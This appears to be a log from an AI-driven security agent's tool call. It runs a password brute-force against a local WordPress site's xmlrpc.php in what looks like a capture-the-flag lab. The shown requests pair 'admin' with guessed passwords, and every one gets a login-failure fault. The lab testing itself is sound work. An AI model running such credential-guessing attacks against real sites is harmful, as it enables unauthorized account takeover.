Content-Type: text/xml; charset=UTF-8
Content-Length: 416

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>403</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>Nombre de usuario o contraseña incorrectos.</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>

Regexp Match: not found

--- Request #27 ---
URL: http://127.0.0.1:32828/xmlrpc.php
Path: /xmlrpc.php
HTTPS: false
Status: 200
Size: 416 bytes
Duration: 51ms
request #27 packet (preview):
POST /xmlrpc.php HTTP/1.1
Host: 127.0.0.1:32828
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: text/xml
Content-Length: 233

<?xml version="1.0" encoding="utf-8"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>admin</string></value></param><param><value><string>administrator</string></value></param></params></methodCall>
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-752555989.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 19:27:01 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 416

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>403</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>Nombre de usuario o contraseña incorrectos.</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>

Regexp Match: not found

--- Request #28 ---
URL: http://127.0.0.1:32828/xmlrpc.php
Path: /xmlrpc.php
HTTPS: false
Status: 200
Size: 416 bytes
Duration: 41ms
request #28 packet (preview):
POST /xmlrpc.php HTTP/1.1
Host: 127.0.0.1:32828
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: text/xml
Content-Length: 227

<?xml version="1.0" encoding="utf-8"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>admin</string></value></param><param><value><string>wpadmin</string></value></param></params></methodCall>
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3877137893.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 19:27:01 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 416

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>403</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>Nombre de usuario o contraseña incorrectos.</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>

Regexp Match: not found

--- Request #29 ---
URL: http://127.0.0.1:32828/xmlrpc.php
Path: /xmlrpc.php
HTTPS: false
Status: 200
Size: 416 bytes
Duration: 43ms
request #29 packet (preview):
POST /xmlrpc.php HTTP/1.1
Host: 127.0.0.1:32828
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: text/xml
Content-Length: 234

<?xml version="1.0" encoding="utf-8"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>admin</string></value></param><param><value><string>wordpressadmin</string></value></param></params></methodCall>
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4181109974.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 19:27:01 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 416

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>403</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>Nombre de usuario o contraseña incorrectos.</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>

Regexp Match: not found

--- Request #30 ---
URL: http://127.0.0.1:32828/xmlrpc.php
Path: /xmlrpc.php
HTTPS: false
Status: 200
Size: 416 bytes
Duration: 33ms
request #30 packet (preview):
POST /xmlrpc.php HTTP/1.1
Host: 127.0.0.1:32828
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: text/xml
Content-Length: 228

<?xml version="1.0" encoding="utf-8"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>admin</string></value></param><param><value><string>flagflag</string></value></param></params></methodCall>
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2869318514.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 19:27:01 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 416

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>403</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>Nombre de usuario o contraseña incorrectos.</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>

Regexp Match: not found

--- Request #31 ---
URL: http://127.0.0.1:32828/xmlrpc.php
Path: /xmlrpc.php
HTTPS: false
Status: 200
Size: 416 bytes
Duration: 42ms
request #31 packet (preview):
POST /xmlrpc.php HTTP/1.1
Host: 127.0.0.1:32828
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: text/xml
Content-Length: 227

<?xml version="1.0" encoding="utf-8"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>admin</string></value></param><param><value><string>flag123</string></value></param></params></methodCall>
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3841216022.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 19:27:01 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 416

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>403</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>Nombre de usuario o contraseña incorrectos.</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>

Regexp Match: not found

--- Request #32 ---
URL: http://127.0.0.1:32828/xmlrpc.php
Path: /xmlrpc.php
HTTPS: false
Status: 200
Size: 416 bytes
Duration: 38ms
request #32 packet (preview):
POST /xmlrpc.php HTTP/1.1
Host: 127.0.0.1:32828
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: text/xml
Content-Length: 232

<?xml version="1.0" encoding="utf-8"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>admin</string></value></param><param><value><string>flagpassword</string></value></param></params></methodCall>
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3007051522.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 19:27:01 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 416

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>403</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>Nombre de usuario o contraseña incorrectos.</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>

Regexp Match: not found

--- Request #33 ---
URL: http://127.0.0.1:32828/xmlrpc.php
Path: /xmlrpc.php
HTTPS: false
Status: 200
Size: 416 bytes
Duration: 41ms
request #33 packet (preview):
POST /xmlrpc.php HTTP/1.1
Host: 127.0.0.1:32828
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: text/xml
Content-Length: 227

<?xml version="1.0" encoding="utf-8"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>admin</string></value></param><param><value><string>getflag</string></value></param></params></methodCall>
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1364984519.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 19:27:01 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 416

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>403</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>Nombre de usuario o contraseña incorrectos.</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>

Regexp Match: not found

--- Request #34 ---
URL: http://127.0.0.1:32828/xmlrpc.php
Path: /xmlrpc.php
HTTPS: false
Status: 200
Size: 416 bytes
Duration: 50ms
request #34 packet (preview):
POST /xmlrpc.php HTTP/1.1
Host: 127.0.0.1:32828
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: text/xml
Content-Length: 223

<?xml version="1.0" encoding="utf-8"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>admin</string></value></param><param><value><string>ctf</string></value></param></params></methodCall>
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3988946632.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 19:27:01 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 416

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>403</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>Nombre de usuario o contraseña incorrectos.</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>

Regexp Match: not found

--- Request #35 ---
URL: http://127.0.0.1:32828/xmlrpc.php
Path: /xmlrpc.php
HTTPS: false
Status: 200
Size: 416 bytes
Duration: 40ms
request #35 packet (preview):
POST /xmlrpc.php HTTP/1.1
Host: 127.0.0.1:32828
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: text/xml
Content-Length: 226

<?xml version="1.0" encoding="utf-8"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>admin</string></value></param><param><value><string>ctf123</string></value></param></params></methodCall>
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-603469276.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 19:27:01 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 416

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>403</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>Nombre de usuario o contraseña incorrectos.</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>

Regexp Match: not found

--- Request #36 ---
URL: http://127.0.0.1:32828/xmlrpc.php
Path: /xmlrpc.php
HTTPS: false
Status: 200
Size: 416 bytes
Duration: 45ms
request #36 packet (preview):
POST /xmlrpc.php HTTP/1.1
Host: 127.0.0.1:32828
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: text/xml
Content-Length: 226

<?xml version="1.0" encoding="utf-8"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>admin</string></value></param><param><value><string>s3cr3t</string></value></param></params></methodCall>
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1180063092.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 19:27:01 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 416

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>403</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>Nombre de usuario o contraseña incorrectos.</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>

Regexp Match: not found

--- Request #37 ---
URL: http://127.0.0.1:32828/xmlrpc.php
Path: /xmlrpc.p
[info] ... (output truncated at 50000 bytes, see full results in saved file)
[info] multi-packet summary: requests=335, sent=335, responses=335, filtered=0, errors=0, status=map[200:335]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/94_do_http_request_xmlrpc_brute_500/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/94_do_http_request_xmlrpc_brute_500/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/94_do_http_request_xmlrpc_brute_500/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/94_do_http_request_xmlrpc_brute_500/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/94_do_http_request_xmlrpc_brute_500/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/94_do_http_request_xmlrpc_brute_500/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/94_do_http_request_xmlrpc_brute_500/manifest.json)
